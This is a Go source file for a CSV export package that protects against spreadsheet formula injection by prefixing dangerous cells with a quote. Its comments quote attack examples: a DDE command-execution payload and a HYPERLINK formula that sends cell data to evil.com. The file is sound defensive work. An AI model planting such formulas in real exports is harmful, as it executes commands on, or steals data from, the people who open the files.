// Package export provides data export functionality with security protections.
//
// CSV Formula Injection Protection
//
// When users download CSV files and open them in spreadsheet applications like
// Microsoft Excel, Google Sheets, or LibreOffice Calc, cells starting with
// certain characters are interpreted as formulas. Malicious data could exploit
// this to execute arbitrary code or exfiltrate data.
//
// Dangerous prefix characters:
//   - = (equals): Standard formula prefix, e.g., =SUM(A1:A10)
//   - + (plus): Alternative formula prefix in some spreadsheets
//   - - (minus): Alternative formula prefix, also used in DDE attacks
//   - @ (at): Used for function calls in some spreadsheets
//   - \t (tab): Can be used to escape cell boundaries
//   - \r (carriage return): Can inject content into adjacent cells
//   - \n (newline): Can inject content into cells below
//
// Example attack vectors:
//   - =CMD|'/C calc'!A0          (Windows command execution via DDE)
//   - =HYPERLINK("http://evil.com/steal?data="&A1, "Click")
//   - @SUM(A1:A10)               (LibreOffice function syntax)
//
// This package prefixes all dangerous values with a single quote ('), which
// forces spreadsheet applications to treat the cell as literal text rather
// than a formula. This is the industry-standard mitigation technique.
//
// Reference: OWASP CSV Injection
// https://owasp.org/www-community/attacks/CSV_Injection
package export

import (
	"encoding/csv"
	"fmt"
	"io"
	"regexp"
	"strings"
	"time"
	"unicode"
)

// csvFormulaPrefix matches characters that trigger formula execution in spreadsheets.
// See package documentation for the full security rationale.
var csvFormulaPrefix = regexp.MustCompile(`^[=+\-@\t\r\n]`)

// FormatValue converts any value to a string safe for CSV export.
//
// This function applies formula injection protection to string values by
// prefixing dangerous characters with a single quote. Numeric types, booleans,
// and nil values are safe by definition and pass through without modification.
//
// Type handling:
//   - nil: Returns empty string
//   - []byte: Converted to string, then protected
//   - time.Time: Formatted as RFC3339
//   - Numeric types (int*, uint*, float*): Formatted with %v (safe, no prefix needed)
//   - bool: Formatted as "true" or "false"
//   - string: Protected if starts with dangerous character
//   - Other types: Converted via fmt.Sprintf("%v"), then protected
func FormatValue(v any) string {
	switch val := v.(type) {
	case nil:
		return ""
	case []byte:
		return escapeIfDangerous(string(val))
	case time.Time:
		return val.Format(time.RFC3339)
	case int, int8, int16, int32, int64, uint, uint8, uint16, uint32, uint64, float32, float64:
		// Numeric types are safe - cannot trigger formula injection
		return fmt.Sprintf("%v", val)
	case bool:
		return fmt.Sprintf("%v", val)
	case string:
		return escapeIfDangerous(val)
	default:
		return escapeIfDangerous(fmt.Sprintf("%v", val))
	}
}

// escapeIfDangerous prefixes the string with a single quote if it starts
// with a character that could trigger formula execution in spreadsheets.
//
// This function also detects whitespace-prefixed attacks where dangerous
// characters are hidden after leading spaces, tabs, or Unicode whitespace.
// When spreadsheet applications (Excel, Sheets, Calc) trim leading whitespace
// before evaluating cells, hidden formulas can execute.
//
// Example attack: " =CMD|'/C calc'!A0" bypasses naive first-char checks
// but executes when Excel trims the leading space.
func escapeIfDangerous(s string) string {
	if len(s) == 0 {
		return s
	}

	// Fast path: immediate dangerous character at position 0
	if csvFormulaPrefix.MatchString(s) {
		return "'" + s
	}

	// Fast path: first char is printable ASCII (not space, 0x21-0x7E)
	// These cannot be whitespace and weren't caught by regex, so safe
	first := s[0]
	if first > 0x20 && first < 0x7F {
		return s
	}

	// First char might be whitespace (ASCII space, Unicode space, etc.)
	// Check if there's a dangerous character hidden after the whitespace
	trimmed := strings.TrimLeftFunc(s, unicode.IsSpace)

	if len(trimmed) > 0 && csvFormulaPrefix.MatchString(trimmed) {
		// Prefix the ORIGINAL string to preserve data integrity
		return "'" + s
	}

	return s
}

// WriteCSV writes tabular data to w in CSV format with formula injection protection.
//
// All string values are automatically protected against CSV formula injection.
// The output conforms to RFC 4180 via the standard library's encoding/csv package.
//
// Parameters:
//   - w: Destination writer (typically http.ResponseWriter or *os.File)
//   - columns: Header row with column names
//   - rows: Data rows, where each row is a slice of values
//
// Returns an error if writing fails at any point. Partial output may have
// been written before the error occurred.
func WriteCSV(w io.Writer, columns []string, rows [][]any) error {
	cw := csv.NewWriter(w)

	// Write header row
	if err := cw.Write(columns); err != nil {
		return fmt.Errorf("write header: %w", err)
	}

	// Write data rows with formula protection
	record := make([]string, len(columns))
	for _, row := range rows {
		for i := range record {
			if i < len(row) {
				record[i] = FormatValue(row[i])
			} else {
				record[i] = ""
			}
		}
		if err := cw.Write(record); err != nil {
			return fmt.Errorf("write row: %w", err)
		}
	}

	cw.Flush()
	return cw.Error()
}

